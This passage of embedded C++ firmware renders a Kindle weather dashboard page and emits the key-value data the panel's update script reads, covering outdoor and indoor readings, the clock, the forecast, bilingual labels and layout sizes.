    if (inv) p += F("</div>");

    // ── The grid ────────────────────────────────────────────────────────────
    // Broken into rows the way the layout chose — two side by side, or one
    // under the other when that sets them larger — and every cell at the one
    // size it chose. EACH ROW DIVIDES ITS OWN WIDTH BY ITS OWN COUNT: two cells
    // are two halves, not two of three thirds with the last one white.
    if (flow.gridNRows) {
        uint8_t used[KZ_GRID_COUNT];
        const int n = kdGridUsed(zones, visible, used);

        int at = 0;
        for (int r = 0; r < flow.gridNRows; r++) at = appendGridRow(p, rd, used, n, at, r);
    }

}

/// The clock, or the line printed in its place when there is no time to show.
static void appendClock(String& p, const KindleConfig& skin, uint32_t now) {
    // ── The clock ───────────────────────────────────────────────────────────
    // Not a reading and so not a place, but it is what the right column is for.
    // An e-ink panel on a shelf is read across a room, which is why the time is
    // set at 96 px here and not as the 14 px of grey in a corner it started as.
    if (now > 1000000000u) {
        const time_t when_t = (time_t)now;
        struct tm tmv;
        if (localtime_r(&when_t, &tmv) != nullptr) {
            char hm[12];
            kdFmtTime(hm, sizeof(hm), tmv, skin.timeFormat);
            p += F("<div class=\"clock\">"); p += hm; p += F("</div>");
            // The one clock style that needs markup as well as a rule.
            if (skin.clockStyle == KCLOCK_DATED) {
                char dt[32];
                kdFmtDate(dt, sizeof(dt), tmv, skin.dateFormat);
                p += F("<div class=\"clock-d\">"); p += dt; p += F("</div>");
            }
        } else {
            p += F("<div class=\"clock-x\">");
            p += kdT("no time", "няма час");
            p += F("</div>");
        }
    } else {
        // Not "--:--": a plausible-looking blank clock invites the reader to
        // wonder what time it is, where "clock not set" names the fault.
        p += F("<div class=\"clock-x\">");
        p += kdT("clock not set", "часът не е сверен");
        p += F("</div>");
    }

}

/// The indoor row, with its hairline above it when `rule`.
static void appendIndoor(String& p, const KdRender& rd, const bool visible[KZ_COUNT],
                         bool rule) {
    const KdResolved* res = rd.res;
    const KdFlow& flow = rd.flow;
    const KindleZones& zones = kdSlots();

    // ── The indoor row ──────────────────────────────────────────────────────
    // One row with the first field set larger, its share of the width what it
    // needs to be — or, when that sets it larger still, the first field on a
    // line of its own and the others under it. Which one, and every size, is
    // the layout's.
    if (flow.inValSz1) {
        uint8_t used[KZ_INDOOR_COUNT];
        const int n = kdIndoorUsed(zones, visible, used);
        if (n > 0) {
            // The hairline separates the row from what is above it in the
            // same column: the clock upright, the outdoor grid on its side.
            // Upright with no clock there is nothing above it.
            if (rule) p += F("<div class=\"inrule\"></div>");
            p += F("<div class=\"lab\">");
            char head[72];
            kdGroupInText(head, sizeof(head), res, used, n);
            appendEscaped(p, head);
            p += F("</div><table class=\"inrow\"><tr>");
            // THE FIRST FIELD CARRIES NO CAPTION and spends the line on type
            // instead. The heading directly above it already says which room
            // this is, and "TEMP" under it says nothing a degree sign has not
            // already said. The others keep theirs and, on one line, sit on
            // its bottom edge, so the values line up along one edge rather
            // than along their tops.
            //
            // THREE, UPRIGHT, ARE TWO COLUMNS (flow.inCol): the other two one
            // above the other in the second cell, which sits on the same
            // bottom edge, so the lower one lines up with the first.
            const int firstW = flow.inStack ? 100 : (int)((flow.inW1Pm + 5) / 10);
            const bool col = flow.inCol && n == 3 && !flow.inStack;
            for (int i = 0; i < n; i++) {
                if (i == 1 && flow.inStack)
                    p += F("</tr></table><table class=\"inrow inrow2\"><tr>");
                if (col && i == 2) {
                    p += F("<div class=\"inb\">");
                } else {
                    // Alone, it stands in the middle of the column.
                    p += n == 1 ? F("<td class=\"c1\" width=\"") : F("<td width=\"");
                    if (i == 0)            p += firstW;
                    else if (flow.inStack) p += (100 / (n - 1));
                    else if (col)          p += (100 - firstW);
                    else                   p += ((100 - firstW) / (n - 1));
                    p += F("%\">");
                }
                appendCell(p, rd, used[i], i == 0 ? "iv iv-1" : "iv", i != 0);
                if (col && i == 1) continue;
                if (col && i == 2) p += F("</div>");
                p += F("</td>");
            }
            p += F("</tr></table>");
        }
    }

}

static void appendTopBlock(String& p, const KindleConfig& skin, uint32_t now,
                           const KdRender& rd) {
    bool visible[KZ_COUNT];
    kdZoneVisibility(rd.res, visible);
    const bool clock = rd.flow.clock;
    // Nothing for the right column: the outdoor group has the page's width.
    const bool wide = !clock && !rd.flow.inValSz1;

    // A TABLE, not a grid or flexbox. The reader is a browser from 2014 with no
    // CSS Grid and a flexbox implementation that is not worth finding the edges
    // of; the rest of this page is tables for the same reason.
    p += wide ? F("<table class=\"top\"><tr><td class=\"col-l\" width=\"100%\">")
              : F("<table class=\"top\"><tr><td class=\"col-l\" width=\"50%\">");
    appendOutdoor(p, skin, rd, visible);
    if (!wide) {
        p += F("</td><td class=\"col-r sep\" width=\"50%\">");
        // Not a reading and so not a place, but it is what the right column
        // is for — unless it is switched off, and the indoor row moves up.
        if (clock) appendClock(p, skin, now);
        appendIndoor(p, rd, visible, clock);
    }
    p += F("</td></tr></table>");
}

static void handleKindleData(AsyncWebServerRequest* req) {
    // A unit of the heap budget first, before anything is built: no unit,
    // a 503, and the reader keeps its last page.
    WebUnit unit;
    if (!unit.ok()) { sendBusyResponse(req); return; }

    // THE LANGUAGE, FIRST, BEFORE ANYTHING IS WORDED. kdT() and the weekday and
    // month tables read one ambient value rather than taking a parameter each —
    // see DashboardStrings.h for why — and this is where it is set. Every page
    // is rendered start to finish on the async web server's own task, so
    // nothing else is looking at it in between.
    kdLangBegin(config.kindle.lang);
    kindleSlotsReady();

    const Latest outT = latestOf(outdoorSensorId(), "temperature");
    const Latest outH = humidityOf(outdoorSensorId());
    const Latest outP = latestOf(outdoorSensorId(), "pressure");
    const Latest inT  = latestOf(indoorSensorId(),  "temperature");
    const Latest inH  = humidityOf(indoorSensorId());
    const Latest inA  = latestOf(indoorSensorId(),  "aqi");
    const uint32_t now = (uint32_t)time(nullptr);

    // tOut is the outdoor temperature for OUT_RANGE, and then — refilled —
    // the chart's first line; tIn is its second. See kdChartPick().
    TrendRing::Hour tOut[TrendRing::HOURS];
    TrendRing::Hour tIn [TrendRing::HOURS];
    TrendRing::Hour tPress[TrendRing::HOURS];
    const bool haveOut = trendRing.series(outdoorSensorId(), "temperature", now, tOut);
    const bool haveP   = trendRing.series(outdoorSensorId(), "pressure",    now, tPress);

    KindleConfig skin = config.kindle;
    kdSkinClamp(skin);
    char buf[24];

    // The page's shape and everything on it, decided once for this payload:
    // the forecast keys, PAGE_MODE and the layout all have to agree on it.
    const bool standalone = kdStandaloneFor(req);
    const uint8_t rot = kdRotFor(req, skin.rotation);
    const bool wall = kdWallFor(skin.pageStyle, rot, req->hasParam("wall"));
    const bool heroLine = wall && (skin.showFlags & KSHOW_CHART);
    if (wall) kdWallSkin(skin);
    KdRender rd;
    kdRenderBegin(rd, skin, now, standalone, false, kdRotLandscape(rot),
                  req->hasParam("col"), wall);

    // Assembled in small blocks, then sent with its length (BlockBuf.h): a
    // growing stream reallocated the whole payload on every byte past 1460.
    KdPayload* pay = new (std::nothrow) KdPayload(std::move(unit));
    if (!pay) { sendBusyResponse(req); return; }
    std::shared_ptr<KdPayload> owner(pay);
    Print* s = pay;
    // The line behind the headline, fetched as /kindle/graph.bmp?line=1.
    kdShellInt(s, "HERO_LINE", heroLine ? 1 : 0);

    // ── Outdoor ──
    fmtTemp(buf, sizeof(buf), outT.value, skin.tempDecimals);
    kdShellVar(s, "OUT_TEMP", outT.ok ? buf : "--");
    kdShellInt(s, "OUT_HUM", outH.ok ? (int)roundf(outH.value) : -1);
    
    if (outP.ok) {
        const float pv = kdPressureValue(outP.value, skin.pressureUnit);
        const int pd = kdPressureDecimals(skin.pressureUnit);
        if (pd) snprintf(buf, sizeof(buf), "%.*f", pd, (double)pv);
        else    fmtInt(buf, sizeof(buf), pv);
        kdShellVar(s, "OUT_PRES", buf);
        kdShellVar(s, "OUT_PRES_UNIT", kdPressureUnitLabel(skin.pressureUnit));
    } else {
        s->print("OUT_PRES=\"--\"\nOUT_PRES_UNIT=\"\"\n");
    }

    if (haveP) {
        const Tendency t = pressureTendency(tPress);
        if (t.have) {
            kdShellVar(s, "OUT_TEND", t.word);
            kdShellVar(s, "OUT_TEND_ARROW", KD_TEND_ARROWS[t.idx]);
            const float dv = kdPressureValue(t.delta, skin.pressureUnit);
            const int ddec = kdPressureDecimals(skin.pressureUnit) + 1;
            s->printf("OUT_TEND_DELTA=\"%+.*f\"\n", ddec, (double)dv);
        } else {
            s->print("OUT_TEND=\"\"\nOUT_TEND_ARROW=\"\"\nOUT_TEND_DELTA=\"\"\n");
        }
    } else {
        s->print("OUT_TEND=\"\"\nOUT_TEND_ARROW=\"\"\nOUT_TEND_DELTA=\"\"\n");
    }

    float mn = 1e9f, mx = -1e9f;
    if (haveOut) {
        for (int i = 0; i < TrendRing::HOURS; i++) {
            if (tOut[i].count) {
                if (tOut[i].min < mn) mn = tOut[i].min;
                if (tOut[i].max > mx) mx = tOut[i].max;
            }
        }
    }
    if (mn <= mx) {
        fmtTemp(buf, sizeof(buf), mn, skin.tempDecimals);
        kdShellVar(s, "OUT_RANGE_LO", buf);
        fmtTemp(buf, sizeof(buf), mx, skin.tempDecimals);
        kdShellVar(s, "OUT_RANGE_HI", buf);
    } else {
        s->print("OUT_RANGE_LO=\"\"\nOUT_RANGE_HI=\"\"\n");
    }

    // The chart's two lines, now that OUT_RANGE has read the outdoor hours.
    // Decided here, applied at the chart below.
    KdChartPick pick;
    kdChartPick(skin, pick);
    bool haveA, haveB;
    kdChartSeries(pick, now, tOut, tIn, haveA, haveB);
    const bool chartFine = kdChartWantsFine(tOut, tIn, haveA, haveB);

    if (outT.ok && outT.ts && now > outT.ts) {
        kdShellUint(s, "OUT_AGE_MIN", (unsigned)((now - outT.ts) / 60));
    } else {
        s->print("OUT_AGE_MIN=0\n");
    }

    bool battWarn = false;
    #ifdef FEATURE_ESPNOW_INGEST
    battWarn = espnowAnyBatteryWarn();
    #endif
    // KSHOW_BATTERY FOLDED IN HERE, not left to the reader. The page tests
    // the flag and the panel did not, so switching the badge off in Settings
    // silenced it on the browser and left it on the Kindle — which is the one
    // of the two that is on the wall being looked at.
    kdShellInt(s, "OUT_BATT_WARN", (battWarn && (skin.showFlags & KSHOW_BATTERY)) ? 1 : 0);

    // ── Indoor ──
    fmtTemp(buf, sizeof(buf), inT.value, skin.tempDecimals);
    kdShellVar(s, "IN_TEMP", inT.ok ? buf : "--");
    kdShellInt(s, "IN_HUM", inH.ok ? (int)roundf(inH.value) : -1);
    if (inA.ok) kdShellInt(s, "IN_AQI", (int)roundf(inA.value));
    else s->print("IN_AQI=\n");
    if (inT.ok && inT.ts && now > inT.ts)
        kdShellUint(s, "IN_AGE_MIN", (unsigned)((now - inT.ts) / 60));
    else
        s->print("IN_AGE_MIN=0\n");

    // ── Clock & Date ──
    if (now > 1000000000u) {
        struct tm tm;
        time_t t = (time_t)now;
        localtime_r(&t, &tm);
        // THE SAME FORMATTERS THE PAGE USES, not a second hardwired pair.
        // These were "%02d:%02d" and "%d %s" while the HTML went through
        // kdFmtTime()/kdFmtDate(), so a reader who chose the twelve-hour clock
        // or an ISO date got it on the browser page and 24-hour, "27 august"
        // on the panel — from one setting, on one device.
        //
        // CLOCK is still not what the panel draws minute to minute: the reader
        // has its own clock and a fetch happens every few minutes at best. It
        // is the sample the reader's own formatting is checked against, and the
        // value the offline page falls back to.
        {
            char tbuf[16];
            kdFmtTime(tbuf, sizeof(tbuf), tm, skin.timeFormat);
            kdShellVar(s, "CLOCK", tbuf);
            // How wide it came out, in thousandths of the type size — the same
            // measurement the places carry, and for the same reason: FBInk
            // draws one size per call and will not say how wide it drew.
            // The boxed and ruled clock styles centre the time, and this is
            // what the reader centres it with.
            kdShellUint(s, "CLOCK_ADVW", kdAdvanceMille(tbuf));

            char dbuf[32];
            kdFmtDate(dbuf, sizeof(dbuf), tm, skin.dateFormat);
            kdShellVar(s, "DATE", dbuf);
        }
        // MONTH_LABEL and YEAR used to be emitted here. Nothing consumed
        // them: update_dash.sh's payload_key_ok() refuses both (so load_kv
        // dropped them on every fetch) and the script never names either one.
        // The panel's date comes from DATE, and the week strip's month from
        // WK_MON_MONTH / WK_SUN_MONTH. Two dead assignments in a payload this
        // device fetches over WiFi every DATA_EVERY minutes.

        int wday = (tm.tm_wday + 6) % 7; // 0=Mon..6=Sun
        time_t monday = kdDayAt(tm, -wday);
        for (int i = 0; i < 7; i++) {
            time_t day = kdDayAt(tm, i - wday);
            struct tm dtm;
            localtime_r(&day, &dtm);
            // Uppercased (.wd-n is text-transform:uppercase) and measured.
            //
            // MEASURED BECAUSE .wd IS text-align:center. The panel drew both
            // strings at the cell's left edge while the page centred them in
            // it, which on a seven-cell strip is seven visible mistakes in a
            // row. FBInk will not say how wide it drew something, so the width
            // comes from here — the same measurement every place carries.
            char wkn[16];
            kdUpperUtf8(wkn, sizeof(wkn), kdWeekdayShort(i));
            kdShellVarN(s, "WK%d_NAME", i, wkn);
            s->printf("WK%d_NAMEW=%u\n", i, kdAdvanceMille(wkn));

            char wkd[8];
            snprintf(wkd, sizeof(wkd), "%d", dtm.tm_mday);
            s->printf("WK%d_DAY=%s\n", i, wkd);
            s->printf("WK%d_DAYW=%u\n", i, kdAdvanceMille(wkd));
        }
        kdShellInt(s, "WK_TODAY", wday);

        // THE FORECAST IN THE WEEK STRIP, when the reader asked for it and
        // there is a fresh one: tomorrow and the six days after it. The calendar
        // keys above still go out, for a reader too old to know WK_FC. A day
        // the provider did not cover (OpenWeatherMap stops after five) keeps
        // its name and nothing under it.
        #ifdef MODULE_FORECAST_ENABLED
        const ForecastModule::Data wfc = forecastModule.snapshot();
        const int wst = kdWeekFcStart(skin, wfc, now);
        if (wst >= 0) {
            static const ForecastModule::Period none;
            // WF_NOW: the cell to frame as today, none now the strip starts
            // tomorrow. A script too old to read it frames the first cell.
            s->print("WK_FC=1\nWF_NOW=-1\n");
            for (int i = 0; i < ForecastModule::WEEK_N; i++) {
                const int di = wst + 1 + i;        // tomorrow onwards
                const ForecastModule::Period& d =
                    di < ForecastModule::DAYS_N ? wfc.days[di] : none;
                char wn[24];
                kdUpperUtf8(wn, sizeof(wn), d.valid ? forecastPeriodLabel(d)
                                                    : kdWeekdayAhead(tm.tm_wday, i + 1));
                kdShellVarN(s, "WF%d_NAME", i, wn);
                s->printf("WF%d_NAMEW=%u\n", i, kdAdvanceMille(wn));
                // Saturday or Sunday, drawn darker as the calendar's are.
                const int wd = d.valid && d.wday >= 0 ? d.wday : (tm.tm_wday + i + 1) % 7;
                s->printf("WF%d_WE=%d\n", i, (wd == 0 || wd == 6) ? 1 : 0);
                if (d.valid) {
                    char hi[12], lo[12];
                    snprintf(hi, sizeof(hi), "%d°", (int)lroundf(d.tempC));
                    if (isfinite(d.lowC)) snprintf(lo, sizeof(lo), "/%d°", (int)lroundf(d.lowC));
                    else lo[0] = '\0';
                    s->printf("WF%d_ICON=%d\n", i, weatherIconCode(d.code));
                    kdShellVarN(s, "WF%d_HI", i, hi);
                    kdShellVarN(s, "WF%d_LO", i, lo);
                    s->printf("WF%d_HIW=%u\nWF%d_LOW=%u\n",
                              i, kdAdvanceMille(hi), i, kdAdvanceMille(lo));
                } else {
                    s->printf("WF%d_ICON=\nWF%d_HI=\nWF%d_LO=\nWF%d_HIW=0\nWF%d_LOW=0\n",
                              i, i, i, i, i);
                }
            }
        } else
        #endif
        {
            s->print("WK_FC=0\n");
        }

        // The month heading the web page draws above the week strip:
        // one name when the week stays inside a month, two with a dash
        // between them when it straddles the boundary.
        {
            time_t sunday = kdDayAt(tm, 6 - wday);
            struct tm mv, sv;
            if (localtime_r(&monday, &mv) != nullptr &&
                localtime_r(&sunday, &sv) != nullptr) {
                kdShellVarUpper(s, "WK_MON_MONTH", kdMonth(mv.tm_mon));
                kdShellVarUpper(s, "WK_SUN_MONTH",
                                sv.tm_mon != mv.tm_mon ? kdMonth(sv.tm_mon) : "");
            } else {
                s->print("WK_MON_MONTH=\"\"\nWK_SUN_MONTH=\"\"\n");
            }
        }
    } else {
        s->print("CLOCK=\"--:--\"\nCLOCK_ADVW=0\nDATE=\"\"\n");
        for (int i = 0; i < 7; i++)
        {
            char wkn[16];
            kdUpperUtf8(wkn, sizeof(wkn), kdWeekdayShort(i));
            kdShellVarN(s, "WK%d_NAME", i, wkn);
            s->printf("WK%d_NAMEW=%u\nWK%d_DAY=\nWK%d_DAYW=0\n",
                      i, kdAdvanceMille(wkn), i, i);
        }
        s->print("WK_TODAY=-1\nWK_MON_MONTH=\"\"\nWK_SUN_MONTH=\"\"\nWK_FC=0\n");
    }

    // ── Forecast ──
    // STANDALONE SENDS THE EMPTY SET, exactly as a build without the module
    // does. The mode means "this page has no forecast band", so a reader on an
    // older update_dash.sh — which knows nothing about PAGE_MODE — still draws
    // no forecast rather than a stale one under a layout that has no room for
    // it. One rule, two vintages of reader.
    #ifdef MODULE_FORECAST_ENABLED
    const ForecastModule::Data fc = forecastModule.snapshot();
    // NOTHING FETCHED YET IS THE EMPTY SET TOO: its temperatures are NaN, and
    // a NaN made an integer is 2147483647 on this core.
    if (!standalone && fc.valid) {
        kdShellVar(s, "FC_SUMMARY", forecastSummary(fc));
        // Its width, for the wall page, which sets it as large as its column
        // allows — see draw_forecast_body().
        kdShellUint(s, "FC_SUMMARY_ADVW", kdAdvanceMille(forecastSummary(fc)));
        kdShellInt(s, "FC_CODE", fc.code);
        // FC_ICON, NOT FC_CODE, IS WHAT THE PANEL DRAWS WITH. It has eleven BMP
        // files, one per range, and no way to reduce a code itself — so it looked
        // for fc_2_52.bmp on a partly-cloudy afternoon, did not find it, and drew
        // the circled question mark that means "no forecast at all". FC_CODE stays
        // for anything that wants the raw number.
        kdShellInt(s, "FC_ICON", weatherIconCode(fc.code));
        kdShellRound(s, "FC_HIGH", fc.highC);
        kdShellRound(s, "FC_LOW", fc.lowC);
        kdShellRound(s, "FC_WIND", fc.windKph);

        // How old the forecast is, formatted here rather than on the panel: the
        // page draws "· 8 мин" beside the wind and the panel drew nothing, so the
        // one line that says whether to believe the forecast was on one of the two
        // screens. Formatted rather than sent as a number because the wording is
        // the collector's language decision, like every other string it sends.
        {
            char age[16];
            forecastAgeText(age, sizeof(age), fc.fetchedAt, (uint32_t)time(nullptr));
            kdShellVar(s, "FC_AGE", age);
        }
        // And as a number, so a reader that has lost this collector can go on
        // counting instead of repeating the last "8 min" for hours.
        kdShellUint(s, "FC_AGE_MIN", kdAgeSec(fc.fetchedAt, now) / 60u);
        // Five, whichever way up the page is: the upright page draws the first
        // three and the landscape one all five, and a payload that carried
        // only what this page draws would leave the reader holding the last
        // page's fourth and fifth after it was turned.
        // The hours whenever the week strip holds the days — see
        // appendForecastSection().
        const bool olHourly = kdWeekFcStart(skin, fc, now) >= 0;
        for (int i = 0; i < KD_FC_COLS; i++) {
            const ForecastModule::Period& ol = fc.outlookAt(i, olHourly);
            // forecastPeriodLabel(), NOT .label — the same call the HTML renderer
            // makes. The stored string was written when the provider was last
            // polled, so on this path it was still the language that was set then:
            // switch to Bulgarian and the browser page said ПН/ВТ/СР while the
            // panel on the wall said MON/TUE/WED for up to six hours. Which is the
            // exact defect Period::wday was added to remove.
            char oll[24];
            kdUpperUtf8(oll, sizeof(oll), isfinite(ol.tempC) ? forecastPeriodLabel(ol) : "");
            kdShellVarN(s, "FC%d_LABEL", i, oll);
            s->printf("FC%d_LABELW=%u\n", i, kdAdvanceMille(oll));
            s->printf("FC%d_CODE=%d\n", i, ol.code);
            s->printf("FC%d_ICON=%d\n", i, weatherIconCode(ol.code));

            // The temperature as it is DRAWN, degree included, because .per is
            // centred and what has to be measured is the whole string.
            char olt[12];
            snprintf(olt, sizeof(olt), "%d°", isfinite(ol.tempC) ? (int)roundf(ol.tempC) : 0);
            // A column with no temperature has no label either, so it is not drawn.
            if (isfinite(ol.tempC)) s->printf("FC%d_TEMP=%d\n", i, (int)roundf(ol.tempC));
            else                    s->printf("FC%d_TEMP=\n", i);
            s->printf("FC%d_TEMPW=%u\n", i, kdAdvanceMille(olt));
            if (!isnan(ol.lowC))
                s->printf("FC%d_LOW=%d\n", i, (int)roundf(ol.lowC));
            else
                s->printf("FC%d_LOW=\n", i);
        }
    } else {
        kdForecastKeysEmpty(s);
    }
    #else
    kdForecastKeysEmpty(s);
    #endif

    // ── UI labels ──
    kdShellVar(s, "LBL_OUTSIDE", KD_T("OUTSIDE", "НАВЪН"));
    kdShellVar(s, "LBL_INSIDE", KD_T("INSIDE", "ВЪТРЕ"));
    kdShellVar(s, "LBL_LAST24", chartFine ? KD_T("LAST 2 HOURS", "ПОСЛЕДНИТЕ 2 ЧАСА")
                                          : KD_T("LAST 24 HOURS", "ПОСЛЕДНИТЕ 24 ЧАСА"));
    kdShellVar(s, "LBL_FORECAST", KD_T("FORECAST", "ПРОГНОЗА"));
    {
        char note[96];
        kdFooterNote(note, sizeof(note));
        kdShellVar(s, "LBL_MEASURED", note);
    }
    kdShellVar(s, "LBL_NO_READING", KD_T("no reading", "няма данни"));
    // Drawn by the reader where the chart would be when the image is not there
    // — a missing fetch, or one that arrived half-written. The reader has its
    // own English fallback, so an older collector still says something.
    kdShellVar(s, "LBL_NO_CHART", KD_T("No chart yet", "Още няма графика"));
    kdShellVar(s, "LBL_WIND", KD_T("wind", "вятър"));
    kdShellVar(s, "LBL_KMH", KD_T("km/h", "км/ч"));
    kdShellVar(s, "LBL_TO", KD_T("to", "до"));

    // What the panel writes when it cannot reach this collector — which is,
    // necessarily, wording it cannot ask for at the moment it needs it. The
    // reader keeps whatever the last successful fetch gave it, so the message
    // is in the reader's language for every outage after the first contact,
    // and in the script's English fallback before that. A panel that has never
    // reached its collector is also a panel nobody has set a language on.
    kdShellVar(s, "LBL_OFFLINE", KD_T("Cannot reach", "Няма връзка с"));
    // Over the last readings, with the time they came after it.
    kdShellVar(s, "LBL_LOST", KD_T("No link since", "Няма връзка от"));
    kdShellVar(s, "LBL_OFFLINE_HINT",
               KD_T("Check WiFi, or KUAL → Settings → Find collector",
                    "Проверете WiFi, или KUAL → Settings → Find collector"));

    // The chart's key, worded here so the panel and the page say the same
    // thing in the same language. The page sets the band clause in grey after
    // the first label; the panel draws it as one line for the same reason it
    // draws everything as one line — there is no inline markup on a
    // framebuffer — so it arrives without the leading comma the HTML needs.
    // A place chosen for a line is named by its caption.
    const char* keyOut = pick.label[0] ? pick.label[0] : KD_T("outside mean", "средно навън");
    kdShellVar(s, "LBL_KEY_OUT",  keyOut);
    kdShellVar(s, "LBL_KEY_BAND", KD_T("shaded band = hourly low to high",
                                       "сивото е час. мин–макс"));
    {
        char keyIn[48];
        snprintf(keyIn, sizeof(keyIn), "%s%s",
                 pick.label[1] ? pick.label[1] : KD_T("inside", "вътре"),
                 pick.own && haveB ? KD_T(" (right)", " (вдясно)") : "");
        kdShellVar(s, "LBL_KEY_IN", keyIn);
    }
    // The page sets the first label at #444 and the band clause after it at
    // #777, in one line of markup. On a framebuffer that is two draws at two
    // greys, and the second one starts where the first ended — which FBInk
    // will not say. Measured here, like every other width the reader needs.
    kdShellUint(s, "KEY_OUT_ADVW", kdAdvanceMille(keyOut));

    // ── The eleven places ──
    //
    // The configurable layout, emitted alongside the fixed OUT_*/IN_* keys
    // rather than instead of them. A Kindle running an older copy of
    // update_dash.sh keeps working from the keys it knows; a current one draws
    // the places and ignores them. Nobody has to update the reader and the
    // collector in the same minute.
    emitZones(s, skin, rd);

    // ── Metadata ──
    const uint16_t resW = skin.fbinkResW ? skin.fbinkResW : (uint16_t)KINDLE_PAGE_W;

    // ── Where everything goes ───────────────────────────────────────────────
    // The layout worked out for what is on the page — see KindleFlow.h — as
    // the layout file's own names, at this panel's size. The reader lays them
    // over the file it loaded, so the file stays the description of
    // everything that does not move. A reader running an older update_dash.sh
    // drops every LY_ key and keeps drawing the fixed page it always has,
    // from the GRID_ROWS, PAGE_MODE and CH_* keys above and below, which keep
    // their old meaning for it.
    {
        // PRINTED AS THEY ARE WORKED OUT, with no table of them: the table
        // was 784 bytes of RAM held for good, for one loop over it.
        struct Out { Print* s; uint16_t resW; };
        Out o = {s, skin.fbinkResW};
        kdFlowPanelKeys(rd.flow, resW, [](void* c, const char* key, int v) {
            const Out& o = *(const Out*)c;
            // The size /kindle/graph.bmp?w=&h= will actually serve, which the
            // panel then requires the image to be: clampW's and clampH's, not
            // the flow's. A height of 0 is "no chart", and stays 0.
            if (!strcmp(key, "GR_W"))
                v = ChartBmp::clampW((uint16_t)v, o.resW);
            else if (!strcmp(key, "GR_H") && v > 0)
                v = ChartBmp::clampH((uint16_t)v, o.resW);
            o.s->printf("LY_%s=%d\n", key, v);
        }, &o);
        char rows[16];
        kdFlowRowsText(rd.flow, rows, sizeof(rows));
        kdShellVar(s, "LY_GRID_ROWS", rows);
    }
    // The page's own size, which on its side is the panel's turned: the reader
    // draws in those coordinates and leaves the turning to the framebuffer.
    // The layout keys above are scaled by the SHORT side on either page.
    const uint16_t resH = (resW > 600) ? 1448 : 800;
    const bool land = kdRotLandscape(rot);
    kdShellUint(s, "RES_W", land ? resH : resW);
    kdShellUint(s, "RES_H", land ? resW : resH);
    kdShellInt(s, "PAGE_ROT", (int)rot * 90);
    kdShellVar(s, "LANG", KD_T("en", "bg"));
    kdShellInt(s, "DECIMALS", skin.tempDecimals);
    kdShellInt(s, "CLOCK_STYLE", skin.clockStyle);
    // The face (KFACE_*), for the panel to draw in when the reader has its
    // files; a list of the reader's own names is a browser thing, and the
    // panel keeps Bookerly for it. An older script ignores the key.
    kdShellInt(s, "FONT_FACE", skin.face < KFACE_CUSTOM ? skin.face : KFACE_BOOKERLY);
    // How the week strip's cells are drawn (KWEEK_*), and the dividing lines:
    // their thickness at this panel's size, their pens and their style
    // (0 solid, 1 dashed, 2 dotted). A reader too old to know these draws
    // the page's defaults, which are what 0 in each means anyway.
    kdShellInt(s, "WK_STYLE", kdWeekStyle(skin));
    kdShellInt(s, "RULE_PX", kdfMax(1, kdFlowPanel(kdRulePx(skin), resW)));
    s->printf("RULE_INK=%s\nRULE_SOFT=%s\nRULE_STYLE=%d\n",
              kdRuleFbink(kdRuleInk(skin), false), kdRuleFbink(kdRuleInk(skin), true),
              kdRuleStyle(skin));
    kdShellInt(s, "TIME_FORMAT", skin.timeFormat);
    kdShellUint(s, "SHOW_FLAGS", skin.showFlags);

    // THE SWITCHES SPELT OUT, one key each, rather than left as bits of
    // SHOW_FLAGS for the reader to mask. Decoding them there would be a second
    // copy of KSHOW_CHART's numeric value living in a shell script, and the
    // day one of them moves is the day the panel starts hiding the wrong
    // section. The grid and the indoor row are already handled this way —
    // emitZones() sends an empty list for a group that is switched off.
    kdShellInt(s, "SHOW_CHART", (skin.showFlags & KSHOW_CHART) ? 1 : 0);
    kdShellInt(s, "SHOW_WEEK", (skin.showFlags & KSHOW_WEEK)  ? 1 : 0);
    kdShellInt(s, "SHOW_CLOCK", (kdShowMask(skin) & KSHOW_CLOCK) ? 1 : 0);

    // THE TIME, FOR THE READER TO SET ITS OWN CLOCK BY — which it does once
    // every SYNC_DAYS days, not on every fetch: between those it keeps its own
    // time, and draws the clock from it whether or not this end answers.
    // TIME_OFF is this collector's zone, daylight saving included, so the
    // panel shows the time the web page shows. Neither is sent without a real
    // time to send: a collector still at 1970 would set the reader back to it.
    kdShellUint(s, "SYNC_DAYS", (unsigned)kdClockSyncDays(skin));
    {
        // The same instant every age in this payload was measured against.
        if (now > 1000000000u) {
            kdShellUint(s, "TIME_UTC", (unsigned long)now);
            // The offset in effect NOW, so the panel follows the change
            // to and from summer time on its next fetch.
            kdShellInt(s, "TIME_OFF", tzOffsetAt((time_t)now));
        } else {
            s->print("TIME_UTC=\nTIME_OFF=\n");
        }
    }

    // WHICH SHAPE THE PAGE IS, decided here and nowhere else. The panel has
    // the coordinates for both and no way to know which applies: only this end
    // knows whether a forecast is coming. A reader running an older
    // update_dash.sh ignores the key and keeps the page it has always drawn.
    kdShellVar(s, "PAGE_MODE", standalone ? "standalone" : "normal");

    // Whether the chart has anything in it, which is what decides if the key
    // under it is drawn — the same test the page makes before drawing its own.
    // A key naming two lines over an empty grid describes a chart that is not
    // there.
    if (chartFine) kdChartUseFine(now, pick, tOut, tIn, haveA, haveB);
    // The alert on what the chart draws, for a plate beside its heading, and
    // ALERTS, every one the page shows: the panel draws itself afresh, chart
    // and all, when that is not what it was.
    kdChartAlerts(pick, now);
    {
        char t[72];
        kdChartAlertText(t, sizeof(t), pick);
        kdShellVar(s, "CH_ALERT", t);
        kdShellUint(s, "CH_ALERTW", kdAdvanceMille(t));
        // The strip's words; its number is left out of ALERTS, or the whole
        // page would be drawn again each time it moves.
        kdShellVar(s, "ALERT_MSG", rd.ban.text);
        kdShellVar(s, "ALERT_SUB", rd.ban.sub);
        String all(t);
        all += rd.ban.text;
        for (int i = 0; i < KZ_COUNT; i++)
            if (rd.res[i].alert[0]) { all += ' '; all += kdZoneKey(i); all += rd.res[i].alert; }
        kdShellVar(s, "ALERTS", all.c_str());
    }
    kdShellInt(s, "CHART_OUT", (haveA && seriesHasData(tOut)) ? 1 : 0);
    kdShellInt(s, "CHART_IN", (haveB && seriesHasData(tIn))  ? 1 : 0);

    // ── The chart's axis, which the image itself cannot carry ───────────────
    //
    // The BMP has no labels and cannot have any: drawing text into a 4-bit
    // image would need a bitmap font on the ESP32 that this firmware does not
    // carry, and the note in ChartBmpCtx says where they belong instead —
    // "in /kindle/data next to the rest of the text, and the script should
    // place them". This is that. Until now the panel showed a bare grid while
    // the browser page showed the same grid with five temperatures down the
    // side and five hours along the bottom, and a grid with no numbers on it
    // is a picture of a chart rather than a chart.
    //
    // THE SAME lo/hi THE IMAGE USES, computed the same way — the 6 % padding
    // with a 0.4° floor, from appendChart() and ChartBmpCtx::init() alike. A
    // second opinion here would label the image with somebody else's scale.
    //
